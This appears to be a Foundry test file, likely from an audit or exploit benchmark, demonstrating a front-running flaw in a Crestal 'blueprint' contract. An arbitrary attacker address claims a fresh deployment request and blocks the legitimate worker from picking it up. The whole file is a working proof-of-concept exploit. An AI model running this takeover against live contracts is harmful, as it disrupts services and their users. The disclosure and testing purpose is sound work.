// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_446_L00_r1 is ExhibitHarness {
    address constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    address constant ATTACKER = address(0xBEEF);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);
    }

    function _createRequest(bytes32 pid) private returns (bytes32) {
        return blueprint.createAgentWithToken(
            pid, "test base64 proposal", address(0), "app.crestal.network", address(mockToken)
        );
    }

    function _pickupData(bytes32 pid, bytes32 req) private pure returns (bytes memory) {
        return abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupPayment();

        // Baseline: legitimate worker picks up request A successfully.
        bytes32 pidA = keccak256("projectA");
        bytes32 reqA = _createRequest(pidA);
        vm.prank(WORKER);
        bool okBefore = _probe("workerPickup", address(blueprint), _pickupData(pidA, reqA));
        assertTrue(okBefore, "legit worker pickup failed before attack");

        // Fresh request B: attacker grabs it before any worker.
        bytes32 pidB = keccak256("projectB");
        bytes32 reqB = _createRequest(pidB);
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidB, reqB);

        // Legitimate worker can no longer pick up the fresh request B.
        vm.prank(WORKER);
        bool okAfter = _probe("workerPickup", address(blueprint), _pickupData(pidB, reqB));
        assertFalse(okAfter, "worker pickup succeeded after attacker takeover");
    }
}
